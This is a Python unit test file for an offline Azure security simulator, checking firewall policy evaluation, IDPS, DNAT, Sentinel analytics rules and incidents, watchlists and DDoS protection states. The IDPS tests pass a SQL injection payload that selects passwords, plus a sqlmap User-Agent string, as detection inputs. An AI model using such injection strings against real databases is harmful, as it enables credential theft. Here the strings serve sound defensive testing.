"""Azure security behaviour engines (grade C, offline, unit level): Firewall policy evaluation extras (threat intel, IP groups, FQDN tags,
TLS inspection, policy-level evaluate), Microsoft Sentinel (onboarding, analytics rules over the audit feed / ingested rows, incidents, watchlists,
connectors, KQL subset), DDoS plan protection state and private endpoint DNS zone groups.
Run: PYTHONPATH=. python3 tests/conformance/test_azure_security_behavior.py"""
import datetime

from core.azure_arm_core import AzureArm, DEFAULT_SUBSCRIPTION as SUB
from core import azure_sentinel_core as sen

RG = f"/subscriptions/{SUB}/resourceGroups/sec-rg"
N = f"{RG}/providers/Microsoft.Network"
WS = f"{RG}/providers/Microsoft.OperationalInsights/workspaces/law1"
SI = f"{WS}/providers/Microsoft.SecurityInsights"
Q = {"api-version": "2023-11-01"}
QS = {"api-version": "2023-02-01"}


def _check(n, c, extra=""):
    if not c:
        raise AssertionError(f"{n} {extra}")
    print("  ok ", n)


def firewall(a):
    put = lambda p, b, q=Q: a.handle("PUT", p, q, b)
    post = lambda p, b: a.handle("POST", p, Q, b)
    vid = f"{N}/virtualNetworks/v1"
    put(vid, {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.0.0.0/16"]},
        "subnets": [{"name": "AzureFirewallSubnet", "properties": {"addressPrefix": "10.0.2.0/26"}}]}})
    put(f"{N}/ipGroups/corp", {"location": "eastus", "properties": {"ipAddresses": ["10.9.0.0/16", "192.168.5.4"]}})
    r = put(f"{N}/firewallPolicies/prem", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "threatIntelMode": "Deny",
            "transportSecurity": {"certificateAuthority": {"name": "ca", "keyVaultSecretId": "https://kv.vault.azure.net/secrets/ca"}},
            "threatIntelWhitelist": {"fqdns": ["allowed.example.com"], "ipAddresses": []}}})
    _check("premium policy created", r["status"] in (200, 201), r)
    app = lambda name, **kw: {"ruleType": "ApplicationRule", "name": name, "sourceAddresses": ["10.0.0.0/16"], "protocols": [{"protocolType": "Https", "port": 443}], **kw}
    coll = lambda name, prio, act, rules: {"ruleCollectionType": "FirewallPolicyFilterRuleCollection", "name": name, "priority": prio, "action": {"type": act}, "rules": rules}
    r = put(f"{N}/firewallPolicies/prem/ruleCollectionGroups/g", {"properties": {"priority": 100, "ruleCollections": [
        coll("apps", 100, "Allow", [app("wu", fqdnTags=["WindowsUpdate"]), app("tls", targetFqdns=["*.contoso.com"], terminateTLS=True),
                                     app("any", targetFqdns=["*"], sourceAddresses=[], sourceIpGroups=[f"{N}/ipGroups/corp"])]),
        coll("net", 200, "Allow", [{"ruleType": "NetworkRule", "name": "grp", "ipProtocols": ["TCP"], "sourceIpGroups": [f"{N}/ipGroups/corp"],
                                    "destinationAddresses": ["*"], "destinationPorts": ["53"]}])]}})
    _check("rule collection group with IP group / FQDN tag created", r["status"] in (200, 201), r)
    ev = lambda **b: post(f"{N}/firewallPolicies/prem/evaluate", b)["body"]
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="testmaliciousdomain.eastus.cloudapp.azure.com", destinationPort=443)
    _check("threat intel Deny blocks before any Allow rule", o["action"] == "Deny" and o["ruleType"] == "ThreatIntel" and o["alerts"], o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="download.windowsupdate.com", destinationPort=443)
    _check("FQDN tag rule allows", o["action"] == "Allow" and o["rule"] == "wu", o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="app.contoso.com", destinationPort=443)
    _check("terminateTLS on Premium with a CA reports tlsInspected", o["rule"] == "tls" and o.get("tlsInspected") is True, o)
    o = ev(protocol="Https", sourceAddress="10.9.4.4", destinationFqdn="x.other.org", destinationPort=443)
    _check("source IP group resolved in an application rule", o["action"] == "Allow" and o["rule"] == "any", o)
    o = ev(protocol="TCP", sourceAddress="192.168.5.4", destinationAddress="8.8.8.8", destinationPort=53)
    _check("source IP group resolved in a network rule", o["action"] == "Allow" and o["rule"] == "grp", o)
    o = ev(protocol="TCP", sourceAddress="172.16.0.1", destinationAddress="8.8.8.8", destinationPort=53)
    _check("outside the IP group -> default deny", o["action"] == "Deny" and o["ruleType"] == "Default", o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="testmaliciousdomain.eastus.cloudapp.azure.com", destinationPort=443, threatIntelIndicators=[])
    put(f"{N}/firewallPolicies/alert", {"location": "eastus", "properties": {"sku": {"tier": "Standard"}, "threatIntelMode": "Alert"}})
    put(f"{N}/firewallPolicies/alert/ruleCollectionGroups/g", {"properties": {"priority": 100, "ruleCollections": [
        coll("all", 100, "Allow", [app("any", targetFqdns=["*"])])]}})
    o = post(f"{N}/firewallPolicies/alert/evaluate", dict(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="testmaliciousdomain.eastus.cloudapp.azure.com", destinationPort=443))["body"]
    _check("Alert mode records the alert and continues to the rules", o["action"] == "Allow" and o["alerts"], o)


def ddos_pe(a):
    put = lambda p, b, q=Q: a.handle("PUT", p, q, b)
    get = lambda p: a.handle("GET", p, Q, None)
    r = put(f"{N}/ddosProtectionPlans/plan1", {"location": "eastus", "properties": {}})
    _check("ddos plan created", r["status"] in (200, 201), r)
    plan = f"{N}/ddosProtectionPlans/plan1"
    vid = f"{N}/virtualNetworks/dv"
    put(vid, {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.5.0.0/16"]}, "enableDdosProtection": True, "ddosProtectionPlan": {"id": plan},
              "subnets": [{"name": "s", "properties": {"addressPrefix": "10.5.1.0/24"}}]}})
    r = put(f"{N}/publicIPAddresses/pip1", {"location": "eastus", "sku": {"name": "Standard"}, "properties": {"publicIPAllocationMethod": "Static",
            "ddosSettings": {"protectionMode": "Enabled", "ddosProtectionPlan": {"id": plan}}}})
    _check("public IP with ddosSettings accepted", r["status"] in (200, 201), r)
    r = put(f"{N}/publicIPAddresses/pip2", {"location": "eastus", "sku": {"name": "Standard"}, "properties": {"publicIPAllocationMethod": "Static", "ddosSettings": {"protectionMode": "Bogus"}}})
    _check("bad protectionMode rejected", r["status"] == 400, r)
    r = put(f"{N}/publicIPAddresses/pip3", {"location": "eastus", "sku": {"name": "Standard"}, "properties": {"publicIPAllocationMethod": "Static",
            "ddosSettings": {"protectionMode": "Enabled", "ddosProtectionPlan": {"id": plan + "x"}}}})
    _check("unknown plan on a public IP rejected", r["status"] == 400, r)
    b = get(plan)["body"]
    _check("plan lists protected vnet and public IP", len(b["properties"]["virtualNetworks"]) == 1 and len(b["properties"]["publicIPAddresses"]) == 1, b)
    st = get(f"{plan}/vyomiProtectionState")["body"]
    _check("protection state: both Protected", st["virtualNetworks"][0]["protectionState"] == "Protected" and st["publicIPAddresses"][0]["protectionState"] == "Protected", st)
    put(vid, {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.5.0.0/16"]}, "enableDdosProtection": False, "ddosProtectionPlan": {"id": plan},
              "subnets": [{"name": "s", "properties": {"addressPrefix": "10.5.1.0/24"}}]}})
    st = get(f"{plan}/vyomiProtectionState")["body"]
    _check("disabling flips the vnet to NotProtected", st["virtualNetworks"][0]["protectionState"] == "NotProtected", st)
    # private endpoint DNS zone group
    put(f"{N}/virtualNetworks/pv", {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.6.0.0/16"]}, "subnets": [{"name": "pe", "properties": {"addressPrefix": "10.6.1.0/24"}}]}})
    sa = f"/subscriptions/{SUB}/resourceGroups/sec-rg/providers/Microsoft.Storage/storageAccounts/secsa1"
    r = a.handle("PUT", sa, {"api-version": "2023-01-01"}, {"location": "eastus", "sku": {"name": "Standard_LRS"}, "kind": "StorageV2"})
    _check("storage account created", r["status"] in (200, 201, 202), r)
    pe = f"{N}/privateEndpoints/pe1"
    r = put(pe, {"location": "eastus", "properties": {"subnet": {"id": f"{N}/virtualNetworks/pv/subnets/pe"},
             "manualPrivateLinkServiceConnections": [{"name": "c", "properties": {"privateLinkServiceId": sa, "groupIds": ["blob"], "requestMessage": "pls"}}]}})
    _check("private endpoint created (manual => Pending)", r["status"] in (200, 201), r)
    conn = r["body"]["properties"]["manualPrivateLinkServiceConnections"][0]["properties"]["privateLinkServiceConnectionState"]["status"]
    _check("manual connection is Pending", conn == "Pending", conn)
    zone = f"{RG}/providers/Microsoft.Network/privateDnsZones/privatelink.blob.core.windows.net"
    r = put(f"{pe}/privateDnsZoneGroups/default", {"properties": {"privateDnsZoneConfigs": [{"name": "blob", "properties": {"privateDnsZoneId": zone}}]}})
    _check("zone group created", r["status"] in (200, 201), r)
    rs = r["body"]["properties"]["privateDnsZoneConfigs"][0]["properties"]["recordSets"]
    _check("zone group derives the A record from customDnsConfigs", rs and rs[0]["recordSetName"] == "secsa1" and rs[0]["ipAddresses"], r["body"])
    r = put(f"{pe}/privateDnsZoneGroups/bad", {"properties": {"privateDnsZoneConfigs": [{"name": "x", "properties": {"privateDnsZoneId": "/subscriptions/x/resourceGroups/g/providers/Microsoft.Storage/storageAccounts/s"}}]}})
    _check("non private-DNS-zone id rejected", r["status"] == 400, r)
    r = a.handle("DELETE", pe, Q, None)
    _check("delete PE also removes its zone groups", a.state.get((pe + "/privateDnsZoneGroups/default").lower()) is None, r)


def sentinel(a):
    put = lambda p, b, q=QS: a.handle("PUT", p, q, b)
    get = lambda p, q=QS: a.handle("GET", p, q, None)
    post = lambda p, b=None, q=QS: a.handle("POST", p, q, b or {})
    a.handle("PUT", WS, {"api-version": "2022-10-01"}, {"location": "eastus", "properties": {"sku": {"name": "PerGB2018"}}})
    r = put(f"{SI}/alertRules/r0", {"kind": "Scheduled", "properties": {}})
    _check("rule before onboarding -> WorkspaceNotOnboarded", r["status"] == 400 and r["body"]["error"]["code"] == "WorkspaceNotOnboarded", r)
    r = put(f"{SI}/onboardingStates/default", {"properties": {}})
    _check("onboarding PUT", r["status"] in (200, 201), r)
    _check("onboarding GET", get(f"{SI}/onboardingStates/default")["status"] == 200)
    rule = lambda q, **kw: {"kind": "Scheduled", "properties": dict({"displayName": "Burst of failures", "enabled": True, "severity": "High", "query": q,
        "queryFrequency": "PT5M", "queryPeriod": "PT1H", "triggerOperator": "GreaterThan", "triggerThreshold": 2, "tactics": ["CredentialAccess"],
        "incidentConfiguration": {"createIncident": True}}, **kw)}
    r = put(f"{SI}/alertRules/bad", rule("Heartbeat | mv-expand X"))
    _check("unsupported KQL operator rejected with a clear message", r["status"] == 400 and "mv-expand" in r["body"]["error"]["message"] and "not supported" in r["body"]["error"]["message"], r)
    r = put(f"{SI}/alertRules/bad2", rule("Heartbeat | where", ))
    _check("malformed KQL rejected", r["status"] == 400, r)
    r = put(f"{SI}/alertRules/bad3", rule("T | where a == 1", queryFrequency="5 minutes"))
    _check("non-ISO frequency rejected", r["status"] == 400, r)
    r = put(f"{SI}/alertRules/fail", rule('SigninLogs | where ResultType != "0" and UserPrincipalName !in (_GetWatchlist("vip") | project 1) | summarize n = count() by UserPrincipalName | where n > 2'))
    _check("nested watchlist subquery is not in the subset", r["status"] == 400, r)
    q = 'SigninLogs | where ResultType != "0" | summarize FailCount = count() by UserPrincipalName | where FailCount >= 3'
    r = put(f"{SI}/alertRules/fail", rule(q, triggerThreshold=0))
    _check("scheduled rule created", r["status"] in (200, 201) and r["body"]["kind"] == "Scheduled", r)
    now = datetime.datetime.now(datetime.timezone.utc)
    rows = [{"TimeGenerated": (now - datetime.timedelta(minutes=i)).isoformat(), "UserPrincipalName": "eve@contoso.com", "ResultType": "50126"} for i in range(1, 4)]
    rows.append({"TimeGenerated": (now - datetime.timedelta(minutes=2)).isoformat(), "UserPrincipalName": "ann@contoso.com", "ResultType": "0"})
    rows.append({"TimeGenerated": (now - datetime.timedelta(hours=3)).isoformat(), "UserPrincipalName": "old@contoso.com", "ResultType": "50126"})
    r = post(f"{SI}/vyomiIngest", {"table": "SigninLogs", "rows": rows})
    _check("ingest rows", r["status"] == 200 and r["body"]["ingested"] == 5, r)
    r = post(f"{SI}/vyomiQuery", {"query": 'SigninLogs | where ResultType == "50126" | summarize c = count() by UserPrincipalName | sort by c desc'})
    _check("ad-hoc KQL: summarize by", r["status"] == 200 and r["body"]["rows"][0] == {"UserPrincipalName": "eve@contoso.com", "c": 3}, r)
    r = post(f"{SI}/vyomiQuery", {"query": 'SigninLogs | where TimeGenerated > ago(1h) and UserPrincipalName has "ann" | project UserPrincipalName'})
    _check("ago() window + has + project", r["body"]["rows"] == [{"UserPrincipalName": "ann@contoso.com"}], r)
    r = get(f"{SI}/incidents")
    incs = r["body"]["value"]
    _check("listing incidents runs the due rule: one incident (old row outside queryPeriod)", len(incs) == 1 and incs[0]["properties"]["severity"] == "High"
           and incs[0]["properties"]["status"] == "New" and incs[0]["properties"]["incidentNumber"] == 1, r)
    _check("second listing does not duplicate (rule not due / digest)", len(get(f"{SI}/incidents")["body"]["value"]) == 1)
    r = post(f"{SI}/vyomiRunAnalytics")
    _check("forced rerun is deduplicated by content digest", r["body"]["results"][0].get("deduplicated") and len(get(f"{SI}/incidents")["body"]["value"]) == 1, r)
    inc = incs[0]["name"]
    ipath = f"{SI}/incidents/{inc}"
    al = post(f"{ipath}/alerts")["body"]["value"]
    _check("incident alerts", len(al) == 1 and al[0]["properties"]["alertDisplayName"] == "Burst of failures", al)
    r = put(ipath, {"properties": {"title": "Burst of failures", "severity": "High", "status": "Closed"}})
    _check("closing without classification rejected", r["status"] == 400, r)
    r = put(ipath, {"properties": {"title": "Burst of failures", "severity": "High", "status": "Closed", "classification": "FalsePositive"}})
    _check("FalsePositive needs a reason", r["status"] == 400, r)
    r = put(ipath, {"properties": {"title": "Burst of failures", "severity": "High", "status": "Active", "owner": {"assignedTo": "soc@contoso.com"}}})
    _check("status -> Active + owner", r["status"] == 200 and r["body"]["properties"]["status"] == "Active" and r["body"]["properties"]["owner"]["assignedTo"] == "soc@contoso.com", r)
    r = put(ipath, {"properties": {"title": "Burst of failures", "severity": "High", "status": "Closed", "classification": "FalsePositive", "classificationReason": "InaccurateData"}})
    _check("closed with classification", r["status"] == 200 and r["body"]["properties"]["classification"] == "FalsePositive", r)
    r = put(f"{SI}/incidents/manual1", {"properties": {"title": "Manual", "severity": "Low"}})
    _check("manual incident created", r["status"] == 201 and r["body"]["properties"]["incidentNumber"] == 2, r)
    # audit feed rule: the simulator's own control-plane events
    r = put(f"{SI}/alertRules/audit", rule("VyomiAuditEvents | where Tags has \"credential-created\" | summarize n=count() by Caller", triggerThreshold=0, queryPeriod="P1D"))
    _check("audit-feed rule created", r["status"] in (200, 201), r)
    r = post(f"{SI}/vyomiQuery", {"query": "AzureActivity | count"})
    _check("audit table resolvable", r["status"] == 200, r)
    r = post(f"{SI}/vyomiQuery", {"query": "NoSuchTable | take 1"})
    _check("unknown table -> SemanticError", r["status"] == 400, r)
    # grouping + suppression
    r = put(f"{SI}/alertRules/grp", rule("Probe | where Hit == 1 | summarize n=count()", triggerThreshold=0, incidentConfiguration={"createIncident": True, "groupingConfiguration": {"enabled": True, "lookbackDuration": "PT5H", "matchingMethod": "AllEntities"}}))
    post(f"{SI}/vyomiIngest", {"table": "Probe", "rows": [{"Hit": 1}]})
    r1 = post(f"{SI}/vyomiRunAnalytics", {"rule": "grp"})["body"]["results"][0]
    post(f"{SI}/vyomiIngest", {"table": "Probe", "rows": [{"Hit": 1}]})
    r2 = post(f"{SI}/vyomiRunAnalytics", {"rule": "grp"})["body"]["results"][0]
    _check("grouping: second alert joins the open incident", r1["incident"] and r2.get("grouped") and r1["incident"] == r2["incident"], (r1, r2))
    ia = get(f"{SI}/incidents/{r1['incident']}")["body"]
    _check("grouped incident counts 2 alerts", ia["properties"]["additionalData"]["alertsCount"] == 2, ia)
    put(f"{SI}/alertRules/sup", rule("Probe | where Hit == 1 | summarize n=count()", triggerThreshold=0, suppressionEnabled=True, suppressionDuration="PT5H"))
    post(f"{SI}/vyomiRunAnalytics", {"rule": "sup"})
    post(f"{SI}/vyomiIngest", {"table": "Probe", "rows": [{"Hit": 1}]})
    s2 = post(f"{SI}/vyomiRunAnalytics", {"rule": "sup"})["body"]["results"][0]
    _check("suppression window blocks the second incident", s2.get("suppressed"), s2)
    # watchlists
    csv_ = "ip,owner\n10.0.0.1,alice\n10.0.0.2,bob\n"
    r = put(f"{SI}/watchlists/vips", {"properties": {"displayName": "VIPs", "provider": "me", "source": "Local file", "itemsSearchKey": "ip", "rawContent": csv_, "contentType": "text/csv"}})
    _check("watchlist from CSV", r["status"] in (200, 201), r)
    items = get(f"{SI}/watchlists/vips/watchlistItems")["body"]["value"]
    _check("watchlist items parsed", len(items) == 2 and items[0]["properties"]["itemsKeyValue"].get("ip"), items)
    r = post(f"{SI}/vyomiQuery", {"query": "_GetWatchlist('vips') | where owner == 'bob' | project ip"})
    _check("_GetWatchlist() in KQL", r["body"]["rows"] == [{"ip": "10.0.0.2"}], r)
    r = put(f"{SI}/watchlists/badwl", {"properties": {"displayName": "x", "provider": "me", "source": "Local file", "itemsSearchKey": "nope", "rawContent": csv_}})
    _check("watchlist search key must be in the header", r["status"] == 400, r)
    # data connectors
    r = put(f"{SI}/dataConnectors/aad", {"kind": "AzureActiveDirectory", "properties": {"tenantId": "t", "dataTypes": {"alerts": {"state": "Enabled"}}}})
    _check("data connector Connected", r["status"] in (200, 201) and r["body"]["properties"]["vyomiConnectionState"] == "Connected", r)
    r = put(f"{SI}/dataConnectors/bad", {"kind": "NotAThing", "properties": {}})
    _check("unknown connector kind rejected", r["status"] == 400, r)
    # not in resource lists
    lst = a.handle("GET", f"{RG}/resources", {"api-version": "2021-04-01"}, None)["body"]["value"]
    _check("Sentinel extension resources are hidden from resource lists", not any("securityinsights" in x["type"].lower() for x in lst), [x["type"] for x in lst][:10])
    r = a.handle("DELETE", f"{SI}/onboardingStates/default", QS, None)
    _check("offboarding deletes the workspace's Sentinel resources", r["status"] == 200 and get(f"{SI}/incidents")["status"] == 400, r)


def firewall2(a):
    put = lambda p, b, q=Q: a.handle("PUT", p, q, b)
    post = lambda p, b: a.handle("POST", p, Q, b)
    pip = f"{N}/publicIPAddresses/fwpip"
    put(pip, {"location": "eastus", "sku": {"name": "Standard"}, "properties": {"publicIPAddressVersion": "IPv4", "publicIPAllocationMethod": "Static"}})
    coll = lambda name, prio, act, rules, t="FirewallPolicyFilterRuleCollection": {"ruleCollectionType": t, "name": name, "priority": prio, "action": {"type": act}, "rules": rules}
    app = lambda name, **kw: {"ruleType": "ApplicationRule", "name": name, "sourceAddresses": ["10.0.0.0/16"], "protocols": [{"protocolType": "Https", "port": 443}], **kw}
    # base policy (Premium) with IDPS Deny + a base rule, child inherits
    r = put(f"{N}/firewallPolicies/base", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "threatIntelMode": "Alert",
            "intrusionDetection": {"mode": "Deny", "configuration": {"signatureOverrides": [{"id": "9000007", "mode": "Alert"}],
                                   "bypassTraffic": [{"name": "trusted", "protocol": "TCP", "sourceAddresses": ["10.0.7.0/24"], "destinationAddresses": ["*"], "destinationPorts": ["443"]}]}}}})
    _check("premium base policy with IDPS config created", r["status"] in (200, 201), r)
    r = put(f"{N}/firewallPolicies/basebad", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "intrusionDetection": {"mode": "Block"}}})
    _check("IDPS mode validated", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/basebad2", {"location": "eastus", "properties": {"sku": {"tier": "Premium"},
            "intrusionDetection": {"mode": "Alert", "configuration": {"bypassTraffic": [{"name": "x", "protocol": "TCP", "sourceAddresses": ["*"]}]}}}})
    _check("bypass entry needs destination + ports", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/basebad3", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "intrusionDetection": {"mode": "Alert", "configuration": {"signatureOverrides": [{"id": "abc", "mode": "Deny"}]}}}})
    _check("signature override id validated", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/bg", {"properties": {"priority": 100, "ruleCollections": [
        coll("web", 100, "Allow", [app("any-https", targetFqdns=["*"])]),
        coll("cats", 150, "Deny", [app("block-social", webCategories=["SocialNetworking", "Gambling"], targetFqdns=[])])]}})
    _check("web categories accepted on Premium", r["status"] in (200, 201), r)
    r = put(f"{N}/firewallPolicies/child", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "basePolicy": {"id": f"{N}/firewallPolicies/base"}}})
    _check("child policy created", r["status"] in (200, 201), r)
    r = put(f"{N}/firewallPolicies/base", {"location": "eastus", "properties": {"sku": {"tier": "Premium"}, "basePolicy": {"id": f"{N}/firewallPolicies/child"}}})
    _check("base-policy cycle rejected", r["status"] == 400 and "Loop" in r["body"]["error"]["code"], r)
    # web categories on Standard are rejected at PUT
    put(f"{N}/firewallPolicies/std", {"location": "eastus", "properties": {"sku": {"tier": "Standard"}}})
    r = put(f"{N}/firewallPolicies/std/ruleCollectionGroups/g", {"properties": {"priority": 100, "ruleCollections": [coll("c", 100, "Deny", [app("cat", webCategories=["Gambling"])])]}})
    _check("web categories need Premium", r["status"] == 400 and "Premium" in r["body"]["error"]["message"], r)
    # evaluate through the child (inherits base rules, IDPS, TI)
    ev = lambda **b: post(f"{N}/firewallPolicies/child/evaluate", b)["body"]
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="www.facebook.com", destinationPort=443)
    _check("web category Deny (base collection priority 100 allows first -> Allow)", o["action"] == "Allow" and o["policyChain"] == ["child", "base"], o)
    put(f"{N}/firewallPolicies/base/ruleCollectionGroups/bg", {"properties": {"priority": 100, "ruleCollections": [
        coll("cats", 100, "Deny", [app("block-social", webCategories=["SocialNetworking", "Gambling"])]), coll("web", 200, "Allow", [app("any-https", targetFqdns=["*"])])]}})
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="www.facebook.com", destinationPort=443)
    _check("web category rule denies a social network FQDN", o["action"] == "Deny" and o["rule"] == "block-social", o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="docs.contoso.com", destinationPort=443)
    _check("non-category FQDN falls to the allow rule", o["action"] == "Allow" and o["rule"] == "any-https", o)
    _check("child inherits settings from the base policy", o["inheritedFrom"].get("intrusionDetection") == "base", o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="docs.contoso.com", destinationPort=443, payload="GET /?id=1 UNION SELECT password FROM users")
    _check("IDPS Deny blocks an allowed flow with a SQLi payload", o["action"] == "Deny" and o["ruleType"] == "IDPS" and o["idpsSignature"] == "9000001"
           and o["alerts"][0]["mode"] == "Deny", o)
    o = ev(protocol="Https", sourceAddress="10.0.7.1", destinationFqdn="docs.contoso.com", destinationPort=443, payload="UNION SELECT x")
    _check("bypassTraffic skips IDPS", o["action"] == "Allow" and not o["alerts"], o)
    o = ev(protocol="Https", sourceAddress="10.0.1.4", destinationFqdn="docs.contoso.com", destinationPort=443, payload="User-Agent: sqlmap/1.7")
    _check("signature override Alert records without blocking", o["action"] == "Allow" and o["alerts"][0]["signatureId"] == "9000007" and o["alerts"][0]["mode"] == "Alert", o)
    # RCG limits / priorities
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/dup", {"properties": {"priority": 100, "ruleCollections": []}})
    _check("duplicate group priority rejected", r["status"] == 400 and "Duplicate" in r["body"]["error"]["code"], r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/lo", {"properties": {"priority": 99, "ruleCollections": []}})
    _check("group priority out of range rejected", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/dupcoll", {"properties": {"priority": 300, "ruleCollections": [coll("a", 100, "Allow", []), coll("b", 100, "Allow", [])]}})
    _check("duplicate collection priority within a group rejected", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/badact", {"properties": {"priority": 301, "ruleCollections": [coll("a", 100, "Dnat", [])]}})
    _check("filter collection with Dnat action rejected", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/duprule", {"properties": {"priority": 302, "ruleCollections": [coll("a", 100, "Allow", [app("x", targetFqdns=["a.com"]), app("x", targetFqdns=["b.com"])])]}})
    _check("duplicate rule name rejected", r["status"] == 400, r)
    for i in range(48):
        put(f"{N}/firewallPolicies/lim/ruleCollectionGroups/g{i}" if a.state.get(f"{N}/firewallPolicies/lim".lower()) else f"{N}/firewallPolicies/lim", {"location": "eastus", "properties": {"sku": {"tier": "Standard"}}} if i == 0 else {"properties": {"priority": 100 + i, "ruleCollections": []}})
    last = None
    for i in range(48, 53):
        last = put(f"{N}/firewallPolicies/lim/ruleCollectionGroups/g{i}", {"properties": {"priority": 100 + i, "ruleCollections": []}})
    _check("more than 50 rule collection groups per policy rejected", last["status"] == 400 and "Limit" in last["body"]["error"]["code"], last)
    # DNAT results
    nat = {"ruleType": "NatRule", "name": "web", "ipProtocols": ["TCP"], "sourceAddresses": ["*"], "destinationAddresses": ["20.1.1.1"], "destinationPorts": ["8443"],
           "translatedAddress": "10.0.1.10", "translatedPort": "443"}
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/natg", {"properties": {"priority": 150, "ruleCollections": [coll("nat", 100, "Dnat", [dict(nat, translatedPort=None)], "FirewallPolicyNatRuleCollection")]}})
    _check("NAT rule needs translatedPort", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/natg", {"properties": {"priority": 150, "ruleCollections": [coll("nat", 100, "Dnat", [dict(nat, destinationAddresses=["1.1.1.1", "2.2.2.2"])], "FirewallPolicyNatRuleCollection")]}})
    _check("NAT rule destination must be exactly one firewall IP", r["status"] == 400, r)
    r = put(f"{N}/firewallPolicies/base/ruleCollectionGroups/natg", {"properties": {"priority": 150, "ruleCollections": [coll("nat", 100, "Dnat", [nat], "FirewallPolicyNatRuleCollection")]}})
    _check("NAT collection created", r["status"] in (200, 201), r)
    o = ev(protocol="TCP", sourceAddress="198.51.100.7", destinationAddress="20.1.1.1", destinationPort=8443)
    tr = o.get("translation") or {}
    _check("DNAT result carries translation (before/after, SNAT, implicit allow)", o["action"] == "Dnat" and tr["destinationAfter"] == {"address": "10.0.1.10", "port": 443}
           and tr["destinationBefore"]["port"] == 8443 and tr["implicitNetworkRuleAllow"], o)


def ddos_inherited(a):
    put = lambda p, b, q=Q: a.handle("PUT", p, q, b)
    get = lambda p: a.handle("GET", p, Q, None)
    plan = f"{N}/ddosProtectionPlans/plan2"
    put(plan, {"location": "eastus", "properties": {}})
    vnet = f"{N}/virtualNetworks/inh"
    put(vnet, {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.8.0.0/16"]}, "enableDdosProtection": True, "ddosProtectionPlan": {"id": plan},
               "subnets": [{"name": "s1", "properties": {"addressPrefix": "10.8.1.0/24"}}]}})
    put(f"{N}/virtualNetworks/open", {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.9.0.0/16"]}, "subnets": [{"name": "s1", "properties": {"addressPrefix": "10.9.1.0/24"}}]}})
    for n in ("ip-inh", "ip-open", "ip-orphan", "ip-off"):
        put(f"{N}/publicIPAddresses/{n}", {"location": "eastus", "sku": {"name": "Standard"}, "properties": {"publicIPAllocationMethod": "Static",
            "ddosSettings": {"protectionMode": "Disabled" if n == "ip-off" else "VirtualNetworkInherited"}}})
    nic = lambda n, v, ip: put(f"{N}/networkInterfaces/{n}", {"location": "eastus", "properties": {"ipConfigurations": [{"name": "ipc", "properties": {
        "subnet": {"id": f"{N}/virtualNetworks/{v}/subnets/s1"}, "publicIPAddress": {"id": f"{N}/publicIPAddresses/{ip}"}}}]}})
    r = nic("nic-inh", "inh", "ip-inh")
    _check("NIC on the protected vnet created", r["status"] in (200, 201), r)
    nic("nic-open", "open", "ip-open")
    st = get(f"{N}/publicIPAddresses/ip-inh/vyomiProtectionState")["body"]
    _check("VirtualNetworkInherited resolves through NIC -> subnet -> VNet plan", st["protectionState"] == "Protected" and st["plan"].lower() == plan.lower() and "inh" in st["inheritedFrom"], st)
    st = get(f"{N}/publicIPAddresses/ip-open/vyomiProtectionState")["body"]
    _check("inherited from a vnet without a plan = NotProtected", st["protectionState"] == "NotProtected" and "no DDoS" in st["reason"], st)
    st = get(f"{N}/publicIPAddresses/ip-orphan/vyomiProtectionState")["body"]
    _check("unassociated inherited IP = NotProtected with the reason", st["protectionState"] == "NotProtected" and "not associated" in st["reason"], st)
    st = get(f"{N}/publicIPAddresses/ip-off/vyomiProtectionState")["body"]
    _check("Disabled stays NotProtected", st["protectionState"] == "NotProtected", st)
    ps = get(f"{plan}/vyomiProtectionState")["body"]
    _check("plan state lists the inheriting public IP", any(p["id"].endswith("ip-inh") and p["protectionState"] == "Protected" for p in ps["publicIPAddresses"]), ps)
    put(vnet, {"location": "eastus", "properties": {"addressSpace": {"addressPrefixes": ["10.8.0.0/16"]}, "enableDdosProtection": False, "ddosProtectionPlan": {"id": plan},
               "subnets": [{"name": "s1", "properties": {"addressPrefix": "10.8.1.0/24"}}]}})
    st = get(f"{N}/publicIPAddresses/ip-inh/vyomiProtectionState")["body"]
    _check("turning the vnet protection off flips the inherited IP", st["protectionState"] == "NotProtected", st)


def waf(a):
    put = lambda p, b: a.handle("PUT", p, {"api-version": "2023-11-01"}, b)
    post = lambda p, b: a.handle("POST", p, {"api-version": "2023-11-01"}, b)
    AG = f"{N}/ApplicationGatewayWebApplicationFirewallPolicies"
    FD = f"{N}/FrontDoorWebApplicationFirewallPolicies"
    r = put(f"{AG}/bad", {"location": "eastus", "properties": {"managedRules": {"managedRuleSets": [{"ruleSetType": "Nope", "ruleSetVersion": "1"}]}}})
    _check("unknown rule set type rejected", r["status"] == 400, r)
